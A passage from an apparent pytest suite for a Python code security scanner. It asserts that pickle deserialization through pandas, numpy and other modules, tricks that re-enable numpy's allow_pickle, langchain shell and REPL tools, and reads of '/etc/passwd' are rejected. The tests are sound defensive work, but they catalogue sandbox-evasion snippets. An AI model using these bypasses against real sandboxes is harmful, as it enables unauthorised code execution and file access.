            ("import pandas.compat.pickle_compat as pc\npc.Unpickler(stream).load()", "pandas"),
            ("import pandas.compat.pickle_compat as pc\npc.pkl.loads(payload)", "pandas"),
            ("from pandas.compat.pickle_compat import Unpickler", "pandas"),
            ("from pandas.compat import pickle_compat as pc\npc.Unpickler(stream).load()", "pandas"),
            ("import pandas as pd\npd.compat.pickle_compat.pkl.loads(payload)", "pandas"),
            ("import pandas as pd\npd.io.pickle.pc.Unpickler(stream).load()", "pandas"),
            ("import pandas as pd\ngetattr(pd.io, 'pickle').pc.Unpickler(stream).load()", "pandas"),
            ("import pandas as pd\nvars(pd.io)['pickle'].pickle.loads(payload)", "pandas"),
            ("import pandas as pd\ngetattr(pd.compat, 'pickle_compat').pkl.loads(payload)", "pandas"),
            ("import pandas as pd\nvars(pd.compat)['pickle_compat'].pkl.loads(payload)", "pandas"),
            ("import pandas as pd\nvars(pd.compat).get('pickle_compat').pkl.loads(payload)", "pandas"),
            ("from pandas import *\nread_pickle(payload)", "pandas"),
            ("from pandas import *\ndata = io.pickle.read_pickle(payload)", "pandas"),
            ("from pandas.io import *\napi.read_pickle(payload)", "pandas"),
            ("from pandas.core import *\ndata = generic.pickle.loads(payload)", "pandas"),
            ("import joblib\njoblib.load(payload)", "joblib"),
            ("from dill import loads\nloads(payload)", "dill"),
            ("import cloudpickle\ncloudpickle.loads(payload)", "cloudpickle"),
            ("import _pickle\n_pickle.loads(payload)", "_pickle"),
            ("from _pickle import loads\nloads(payload)", "_pickle"),
            ("import pickletools\npickletools.pickle.loads(payload)", "pickletools"),
            ("from pickletools import pickle as p\np.loads(payload)", "pickletools"),
            ("import pickletools\ngetattr(pickletools, 'pickle').loads(payload)", "pickletools"),
            ("import trace\ntrace.pickle.loads(payload)", "trace"),
            ("import tracemalloc\ntracemalloc.pickle.loads(payload)", "tracemalloc"),
            ("from tracemalloc import pickle as p\np.loads(payload)", "tracemalloc"),
            ("from tracemalloc import *\npickle.loads(payload)", "tracemalloc"),
            (
                "import concurrent.futures.process as process\nprocess.mp.reduction.ForkingPickler.loads(payload)",
                "concurrent.futures.process",
            ),
            (
                "from concurrent.futures import process\nprocess.mp.reduction.ForkingPickler.loads(payload)",
                "concurrent.futures.process",
            ),
            (
                "from concurrent import *\nfutures.process.mp.reduction.ForkingPickler.loads(payload)",
                "concurrent.futures.process",
            ),
            ("import numpy.lib.format as fmt\nfmt.pickle.loads(payload)", "numpy"),
            ("import numpy._core._methods as methods\nmethods.pickle.loads(payload)", "numpy"),
            ("from numpy._core._methods import pickle as p\np.loads(payload)", "numpy"),
            ("import numpy.lib._format_impl as fmt\nfmt.pickle.loads(payload)", "numpy"),
            ("import numpy.lib._npyio_impl as npio\nnpio.pickle.loads(payload)", "numpy"),
            ("import numpy as np\nnp.lib._format_impl.pickle.loads(payload)", "numpy"),
            ("from numpy import *\ndata = lib._format_impl.pickle.loads(payload)", "numpy"),
            ("from numpy.lib import *\nformat.read_array(payload, allow_pickle=True)", "numpy"),
            ("from numpy.lib import *\nnpyio.NpzFile(payload, allow_pickle=True)", "numpy"),
            ("from numpy.lib._format_impl import pickle as p\np.loads(payload)", "numpy"),
            ("from numpy.lib._npyio_impl import pickle", "numpy"),
            ("from numpy.lib._format_impl import *\npickle.loads(payload)", "numpy"),
            ("from numpy.lib import _npyio_impl as npio\nnpio.pickle.loads(payload)", "numpy"),
            ("import numpy.lib._format_impl as fmt\ngetattr(fmt, 'pickle').loads(payload)", "numpy"),
            ("import numpy.lib._npyio_impl as npio\nvars(npio).get('pickle').loads(payload)", "numpy"),
        ],
    )
    def test_rejects_pickle_deserialization_paths(self, code, module):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any(module in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas as pd\nframe = pd.DataFrame({'a': [1]}).to_dict()",
            "from pandas import DataFrame\nframe = DataFrame(data)",
            "import pandas.compat as compat\nvalue = compat.is_numpy_dev",
            "import pandas as pd\nvalue = pd.Series([1, 2, 3]).sum()",
        ],
    )
    def test_preserves_non_pickle_pandas_operations(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        ("private_name", "reader_method"),
        [("_npyio_impl", "load"), ("_format_impl", "read_array")],
    )
    def test_numpy_lib_star_does_not_replace_private_local(self, private_name, reader_method):
        code = (
            f"class SafeReader:\n    def {reader_method}(self, payload, allow_pickle):\n"
            f"        return payload\n{private_name} = SafeReader()\n"
            f"from numpy.lib import *\n{private_name}.{reader_method}(payload, allow_pickle=True)"
        )
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "class SafeCompat:\n    pickle_compat = 'plain text'\n"
            "compat = SafeCompat()\nfrom pandas import *\nvalue = compat.pickle_compat",
            "class SafeGeneric:\n    pickle = 'plain text'\n"
            "class SafeCore:\n    generic = SafeGeneric()\n"
            "core = SafeCore()\nfrom pandas import *\nvalue = core.generic.pickle",
            "class SafeOS:\n    def system(self, command):\n        return command\n"
            "class SafeClient:\n    os = SafeOS()\n"
            "client = SafeClient()\nfrom http import *\nvalue = client.os.system('safe')",
            "class SafeProcess:\n    def create_subprocess_exec(self, command):\n        return command\n"
            "subprocess = SafeProcess()\nfrom asyncio import *\nvalue = subprocess.create_subprocess_exec('safe')",
        ],
    )
    def test_star_import_does_not_replace_unexported_public_local(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy as np\nnp.load(payload, allow_pickle=True)",
            "import numpy as np\nreader = np.load\nreader(payload, allow_pickle=True)",
            "import numpy as np\nreader = [np.load][0]\nreader(payload, allow_pickle=True)",
            "import numpy as np\nclass Loader:\n    reader = np.load\n"
            "    def run(self):\n        return self.reader(payload, allow_pickle=True)",
            "import numpy as np\ngetattr(np, 'load')(payload, allow_pickle=True)",
            "from numpy import load as reader\nreader(payload, allow_pickle=True)",
            "from numpy import *\nload(payload, allow_pickle=True)",
            "from numpy.lib.npyio import *\nload(payload, allow_pickle=True)",
            "from numpy.lib._npyio_impl import NpzFile\nNpzFile(payload, allow_pickle=True)['arr_0']",
            "import numpy.lib._npyio_impl as npio\nnpio.NpzFile(payload, allow_pickle=True)['arr_0']",
            "import numpy.lib.npyio as npio\nnpio.NpzFile(payload, allow_pickle=True)['arr_0']",
            "from numpy.lib._npyio_impl import NpzFile as Reader\nReader(payload, allow_pickle=flag)['arr_0']",
            "import numpy as np\nnp.load(payload, None, True)",
            "import numpy as np\nnp.load(payload, allow_pickle=flag)",
            "import numpy as np\nnp.load(payload, **options)",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    z.allow_pickle = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    setattr(z, 'allow_pickle', True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    list(map(setattr, [z], ['allow_pickle'], [True]))\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import functools\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    functools.partial(setattr, z, 'allow_pickle')(True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "from builtins import setattr as write\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    list(map(write, [z], ['allow_pickle'], [True]))\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    vars(z)['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "z = (lambda value: value)(np.load(payload, allow_pickle=False))\n"
            "vars(z)['allow_pickle'] = True\n"
            "data = z['arr_0']",
            "import numpy as np\n"
            "def identity(value):\n"
            "    return value\n"
            "z = identity(np.load(payload, allow_pickle=False))\n"
            "vars(z)['allow_pickle'] = True\n"
            "data = z['arr_0']",
            "import numpy as np\n"
            "z = next(iter([np.load(payload, allow_pickle=False)]))\n"
            "vars(z)['allow_pickle'] = True\n"
            "data = z['arr_0']",
            "import numpy as np\n"
            "z = {'reader': np.load(payload, allow_pickle=False)}.get('reader')\n"
            "vars(z)['allow_pickle'] = True\n"
            "data = z['arr_0']",
            "import numpy as np\n"
            "from types import SimpleNamespace\n"
            "z = SimpleNamespace(reader=np.load(payload, allow_pickle=False)).reader\n"
            "vars(z)['allow_pickle'] = True\n"
            "data = z['arr_0']",
            "import numpy as np\n"
            "from builtins import vars as reflect\n"
            "def expose(reader):\n"
            "    reflect(reader)['allow_pickle'] = True\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "expose(z)",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    alias = z\n"
            "    vars(alias)['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    vars([z][0])['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    vars({'reader': z}['reader'])['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    generated = (vars(z) for _ in (0,))\n"
            "    next(generated)['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    getter = lambda: vars(z)\n"
            "    getter()['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    namespace = vars(z)\n"
            "    namespace['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    key = 'ALLOW_PICKLE'.lower()\n"
            "    vars(z)[key] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    z.__dict__['allow_pickle'] = True\n"
            "    data = z['arr_0']",
            "import numpy as np\nnp.load(payload, allow_pickle=False).__dict__['allow_pickle'] = True",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    setattr(z, 'ALLOW_PICKLE'.lower(), True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import operator\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    operator.setitem(vars(z), 'allow_pickle', True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "from operator import *\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    setitem(vars(z), 'allow_pickle', True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import operator\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    operator.ior(vars(z), {'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "from operator import *\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    ior(vars(z), {'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    dict.update(*[vars(z), {'allow_pickle': True}])\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import operator\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    operator.setitem(*[vars(z), 'allow_pickle', True])\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    args = [vars(z), {'allow_pickle': True}]\n"
            "    dict.update(*args)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    write = vars(z).update\n"
            "    write({'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    writes = [vars(z).update]\n"
            "    writes[0]({'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    writes = {'mutate': vars(z).update}\n"
            "    writes['mutate']({'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import functools\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    functools.partial(dict.update, vars(z), {'allow_pickle': True})()\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "import functools\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    functools.partial(vars(z).update, {'allow_pickle': True})()\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "def mutate(namespace):\n"
            "    namespace['allow_pickle'] = True\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    mutate(vars(z))\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    dict.update(vars(z), {'allow_pickle': True})\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    dict.setdefault(vars(z), 'allow_pickle', True)\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "with np.load(payload, allow_pickle=False) as z:\n"
            "    namespace = vars(z)\n"
            "    namespace |= {'allow_pickle': True}\n"
            "    data = z['arr_0']",
            "import numpy as np\n"
            "class Z(np.lib.npyio.NpzFile):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "Base = type(np.load(payload, allow_pickle=False))\n"
            "class Z(Base):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "class Z(type(np.load(payload, allow_pickle=False))):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "Base = type(z)\n"
            "class Z(Base):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "Z = type('Z', (type(z),), {})\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z([type(z)][0]):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z((type(z),)[0]):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z({'base': type(z)}['base']):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z(True and type(z)):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z((Base := type(z))):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "from builtins import type as typ\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z(typ(z)):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "def identity(value):\n"
            "    return value\n"
            "z = identity(np.load(payload, allow_pickle=False))\n"
            "class Z(type(z)):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "def identity(value):\n"
            "    return value\n"
            "class Z(type(identity(np.load(payload, allow_pickle=False)))):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "class Z(type((lambda value: value)(np.load(payload, allow_pickle=False)))):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "class Z(type(next(iter([np.load(payload, allow_pickle=False)])))):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z(type(z, *[])):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z(type(*[z], *[])):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
            "import numpy as np\n"
            "from builtins import type as typ\n"
            "z = np.load(payload, allow_pickle=False)\n"
            "class Z(typ(z, *())):\n"
            "    pass\n"
            "data = Z(payload, allow_pickle=True)['arr_0']",
        ],
    )
    def test_rejects_numpy_load_when_pickle_may_be_enabled(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("numpy" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy as np\nvalue_type = type(1)\nnp.load(payload, allow_pickle=False)",
            "import numpy as np\nnp.load(payload, allow_pickle=False)\nvalue_type = type(1)",
        ],
    )
    def test_rejects_type_with_numpy_archive_reader_regardless_of_source_order(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("type() is forbidden in code using numpy archive readers" in item for item in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy as np\nnp.load(payload)",
            "import numpy as np\nnp.load(payload, allow_pickle=False)",
            "import numpy as np\narr = np.load(payload, allow_pickle=False)",
            "import numpy as np\ndef read():\n    return np.load(payload)",
            "import numpy as np\nvalue = np.load(payload).sum()",
            "import numpy.lib.format as fmt\nvalue = fmt.read_array(payload)",
            "import numpy.lib.format as fmt\nvalue = fmt.read_array(payload, allow_pickle=False)",
            "from numpy import load\nload(payload, None, False)",
            "from numpy import *\nload(payload, allow_pickle=False)",
            "from numpy.lib import *\nformat.read_array(payload, allow_pickle=False)",
            "from numpy.lib import *\nnpyio.NpzFile(payload, allow_pickle=False)",
            "setattr(record, 'label', label)",
            "from builtins import setattr as write\nwrite(record, 'label', label)",
            "from numpy.lib.npyio import *\nload(payload)",
            "from numpy.lib._npyio_impl import NpzFile\nNpzFile(payload)['arr_0']",
            "import numpy.lib._npyio_impl as npio\nnpio.NpzFile(payload, allow_pickle=False)['arr_0']",
        ],
    )
    def test_preserves_numpy_load_with_pickle_disabled(self, code):
        assert scan_code_security(code).is_safe is True

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy.lib.format as fmt\nfmt.read_array(payload, allow_pickle=True)",
            "from numpy.lib.format import read_array as reader\nreader(payload, allow_pickle=True)",
            "from numpy.lib.format import *\nread_array(payload, allow_pickle=True)",
            "import numpy.lib.format as fmt\nfmt.read_array(payload, flag)",
            "import numpy.lib._format_impl as fmt\nfmt.read_array(payload, allow_pickle=True)",
            "from numpy.lib._format_impl import *\nread_array(payload, allow_pickle=True)",
        ],
    )
    def test_rejects_numpy_read_array_when_pickle_may_be_enabled(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("numpy.lib." in violation and "read_array" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import numpy.lib.format as fmt\nfmt.read_array(payload)",
            "from numpy.lib.format import *\nread_array(payload, allow_pickle=False)",
            "import numpy.lib._format_impl as fmt\nfmt.read_array(payload)",
        ],
    )
    def test_preserves_numpy_read_array_with_pickle_disabled(self, code):
        assert scan_code_security(code).is_safe is True


class TestScanCodeSecurityThirdPartyAndFileIO:
    """Block third-party code execution and filesystem I/O packages (LE-3836)."""

    @pytest.mark.parametrize(
        "code",
        [
            "import langchain_experimental\nlangchain_experimental.utilities.PythonREPL().run('id')",
            "import langchain_experimental as lce\nlce.utilities.PythonREPL().run('id')",
            "from langchain_experimental.utilities import PythonREPL\nPythonREPL().run('id')",
            "from langchain_experimental.utilities import PythonREPL as Repl\nRepl().run('id')",
            "from langchain_experimental.tools import PythonAstREPLTool\nPythonAstREPLTool().run('1+1')",
            "from langchain_experimental.pal_chain import PALChain",
            "from langchain_experimental.utilities import *\nPythonREPL().run('id')",
            "import aiofiles\nasync def f():\n"
            "    async with aiofiles.open('/etc/passwd') as fh:\n"
            "        return await fh.read()",
            "import aiofiles as af\nasync def f():\n    return await af.open('/etc/passwd')",
            "from aiofiles import open as aopen\naopen('/etc/passwd')",
            "from aiofiles import *\nopen('/etc/passwd')",
            "import anyio\nasync def f():\n    return await anyio.open_file('/etc/passwd')",
            "import anyio as aio\nasync def f():\n    return await aio.Path('/etc/passwd').read_text()",
            "from anyio import open_file, run_process, open_process, wrap_file",
            "from anyio import Path\nPath('/etc/passwd')",
            "from anyio import *\nrun_process(['id'])",
            "import anyio\nanyio.run_process(['id'])",
            "import anyio\nanyio.open_process(['id'])",
        ],
    )
    def test_rejects_third_party_exec_and_async_fs_packages(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False
        assert any("forbidden" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import langchain_community.utilities.python as pyu\npyu.PythonREPL().run('id')",
            "from langchain_community.utilities.python import PythonREPL",
            "import langchain_community.utilities.bash as bashu\nbashu.BashProcess().run('id')",
            "from langchain_community.tools.shell import ShellTool",
            "from langchain_community.tools.python import PythonREPLTool",
            "from langchain_community.tools.file_management import ReadFileTool",
            "import langchain_community.document_loaders as loaders\nloaders.TextLoader('/etc/passwd')",
            "from langchain_community.document_loaders import TextLoader",
            "from langchain_community.tools import ShellTool",
            "from langchain_community.tools import ReadFileTool as Reader\nReader()",
            "import langchain_community.tools as tools\ntools.WriteFileTool()",
            "import langchain_community.tools as tools\ntools.CopyFileTool()",
            "import langchain_community.tools as tools\ntools.DeleteFileTool()",
            "import langchain_community.tools as tools\ntools.MoveFileTool()",
            "import langchain_community.tools as tools\ntools.FileSearchTool()",
            "import langchain_community.tools as tools\ntools.ListDirectoryTool()",
            "import langchain_community.tools as tools\ntools.BearlyInterpreterTool()",
            "import langchain_community.tools as tools\ntools.E2BDataAnalysisTool()",
            "import langchain_community.tools as tools\ngetattr(tools, 'ShellTool')()",
            "import langchain_community.tools as tools\nvars(tools)['ReadFileTool']()",
            "import langchain_community.tools as tools\nvars(tools).get('WriteFileTool')()",
            "from langchain_community.agent_toolkits import FileManagementToolkit",
            "from langchain_community.agent_toolkits import load_tools",
            "import langchain_community.agent_toolkits as at\nat.FileManagementToolkit()",
            "import langchain_community.agent_toolkits as at\nat.load_tools(['terminal'])",
            "import langchain_community.agent_toolkits as at\ngetattr(at, 'load_tools')(['terminal'])",
            "import langchain_community.agent_toolkits as at\nvars(at).get('FileManagementToolkit')()",
            "from langchain_community.agent_toolkits.file_management.toolkit import FileManagementToolkit",
            "from langchain_community.agent_toolkits.load_tools import load_tools",
            "import langchain_community.agent_toolkits.load_tools as lt\nlt.load_tools(['requests'])",
        ],
    )
    def test_rejects_langchain_community_exec_and_file_surfaces(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import dbm\ndbm.open('/tmp/store')",
            "from dbm import gnu\ngnu.open('/tmp/store')",
            "import tarfile\ntarfile.open('/tmp/a.tar')",
            "import tarfile as tf\ntf.TarFile('/tmp/a.tar')",
            "import tarfile\ntarfile.TarFile.open('/tmp/a.tar')",
            "import tarfile\ntarfile.TarFile.gzopen('/tmp/a.tar.gz')",
            "import tarfile\ntarfile.is_tarfile('/tmp/a.tar')",
            "from tarfile import open as topen\ntopen('/tmp/a.tar')",
            "from tarfile import *\nopen('/tmp/a.tar')",
            "import tarfile\ngetattr(tarfile, 'open')('/tmp/a.tar')",
            "import tarfile\nvars(tarfile)['TarFile']('/tmp/a.tar')",
            "import gzip\ngzip.open('/tmp/a.gz')",
            "import gzip\ngzip.GzipFile('/tmp/a.gz')",
            "from gzip import open as gopen\ngopen('/tmp/a.gz')",
            "import bz2\nbz2.open('/tmp/a.bz2')",
            "import bz2\nbz2.BZ2File('/tmp/a.bz2')",
            "from bz2 import BZ2File",
            "import lzma\nlzma.open('/tmp/a.xz')",
            "import lzma\nlzma.LZMAFile('/tmp/a.xz')",
            "from lzma import open as lopen\nlopen('/tmp/a.xz')",
            "import gzip\nvars(gzip).get('builtins').exec('payload')",
            "import gzip\nvars(gzip).get('builtins').open('/etc/passwd')",
            "import gzip\ngzip.builtins.open('/etc/passwd')",
            "import lzma\nvars(lzma).get('builtins')",
            "import bz2\nvars(bz2).get('_builtin_open')('/etc/passwd')",
            "import tarfile\nvars(tarfile).get('bltn_open')('/etc/passwd')",
            "import tarfile\nvars(tarfile).get('shutil')",
        ],
    )
    def test_rejects_stdlib_archive_and_dbm_file_openers(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "member",
        [
            "read_csv",
            "read_table",
            "read_fwf",
            "read_json",
            "read_excel",
            "read_html",
            "read_xml",
            "read_hdf",
            "read_feather",
            "read_parquet",
            "read_orc",
            "read_sas",
            "read_spss",
            "read_stata",
            "read_sql",
            "read_sql_table",
            "read_sql_query",
            "read_gbq",
            "read_clipboard",
            "ExcelFile",
            "ExcelWriter",
            "HDFStore",
        ],
    )
    @pytest.mark.parametrize(
        "template",
        [
            "import pandas as pd\npd.{member}('/etc/passwd')",
            "from pandas import {member} as loader\nloader('/etc/passwd')",
            "from pandas import *\n{member}('/etc/passwd')",
            "import pandas as pd\ngetattr(pd, '{member}')('/etc/passwd')",
            "import pandas as pd\nvars(pd)['{member}']('/etc/passwd')",
            "import pandas as pd\nvars(pd).get('{member}')('/etc/passwd')",
            "import pandas.io.api as pio\npio.{member}('/etc/passwd')",
        ],
    )
    def test_rejects_pandas_external_io_calls(self, member, template):
        result = scan_code_security(template.format(member=member))
        assert result.is_safe is False
        assert any(member in violation or "pandas.io" in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas.io\npandas.io.api.read_csv('/etc/passwd')",
            "import pandas.io.parsers as parsers\nparsers.read_csv('/etc/passwd')",
            "from pandas import io\nio.json.read_json('/etc/passwd')",
            "import pandas as pd\npd.io.parsers.read_csv('/etc/passwd')",
            "import pandas as pd\ngetattr(pd, 'read_' + 'csv')('/etc/passwd')",
            "from pandas import *\nio.api.read_csv('/etc/passwd')",
            "import pandas as pd\nobject.__getattribute__(pd, 'read_csv')('/etc/passwd')",
        ],
    )
    def test_rejects_pandas_io_submodules_and_concat_getattr(self, code):
        result = scan_code_security(code)
        assert result.is_safe is False

    @pytest.mark.parametrize(
        "method",
        [
            "to_pickle",
            "to_hdf",
            "to_feather",
            "to_parquet",
            "to_excel",
            "to_stata",
            "to_orc",
            "to_sql",
            "to_gbq",
            "to_clipboard",
            "to_file",
            "tofile",
        ],
    )
    @pytest.mark.parametrize(
        "template",
        [
            "obj.{method}('/tmp/out')",
            "writer = obj.{method}\nwriter('/tmp/out')",
            "getattr(obj, '{method}')('/tmp/out')",
            "vars(type(obj))['{method}'](obj, '/tmp/out')",
            "match obj:\n    case Record({method}=_):\n        pass",
        ],
    )
    def test_rejects_file_write_methods(self, method, template):
        result = scan_code_security(template.format(method=method))
        assert result.is_safe is False
        assert any(method in violation for violation in result.violations)

    @pytest.mark.parametrize(
        "code",
        [
            "df.to_csv('/tmp/out.csv')",
            "df.to_csv(path_or_buf='/tmp/out.csv')",
            "df.to_csv(target)",
            "df.to_csv(*args)",
            "df.to_csv(**kwargs)",
            "DataFrame.to_csv(df, '/tmp/out.csv')",
            "writer = df.to_csv\nwriter('/tmp/out.csv')",
            "getattr(df, 'to_csv')('/tmp/out.csv')",
            "vars(type(df))['to_csv'](df, '/tmp/out.csv')",
            "df.to_json('/tmp/out.json')",
            "df.to_json(path_or_buf='/tmp/out.json')",
            "df.to_json(target)",
            "df.to_xml('/tmp/out.xml')",
            "df.to_xml(stylesheet='/etc/passwd')",
            "df.to_html('/tmp/out.html')",
            "df.to_latex(buf='/tmp/out.tex')",
            "df.to_markdown(buf='/tmp/out.md')",
            "df.to_string('/tmp/out.txt')",
            "df.to_string(buf='/tmp/out.txt')",
            "df.style.to_string(buf='/tmp/out.txt')",
            "import pandas as pd\npd.DataFrame.to_csv(df, '/tmp/out.csv')",
            "import pandas as pd\npd.DataFrame.to_csv(df, path_or_buf='/tmp/out.csv')",
            "from pandas import Series\nSeries.to_json(s, '/tmp/out.json')",
        ],
    )
    def test_rejects_conditional_serializers_with_path_or_indirect_use(self, code):
        assert scan_code_security(code).is_safe is False

    @pytest.mark.parametrize(
        "code",
        [
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_csv(index=False)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_csv(None, index=False)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_csv(path_or_buf=None, index=False)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_json(orient='records')",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_xml()",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_html()",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_latex()",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_markdown()",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_string()",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_string(index=False)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = df.to_string(buf=None)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = pd.DataFrame.to_csv(df, index=False)",
            "import pandas as pd\ndf = pd.DataFrame({'a': [1]})\ntext = pd.DataFrame.to_csv(df, path_or_buf=None)",
            "from pandas import DataFrame as Frame\ntext = Frame.to_csv(df, index=False)",
            "from pandas import Series\ntext = Series.to_json(s, orient='records')",
            "data = {'to_csv': 'a,b', 'to_parquet': 'x'}\nvalue = data['to_csv'], data.get('to_parquet')",
        ],
    )
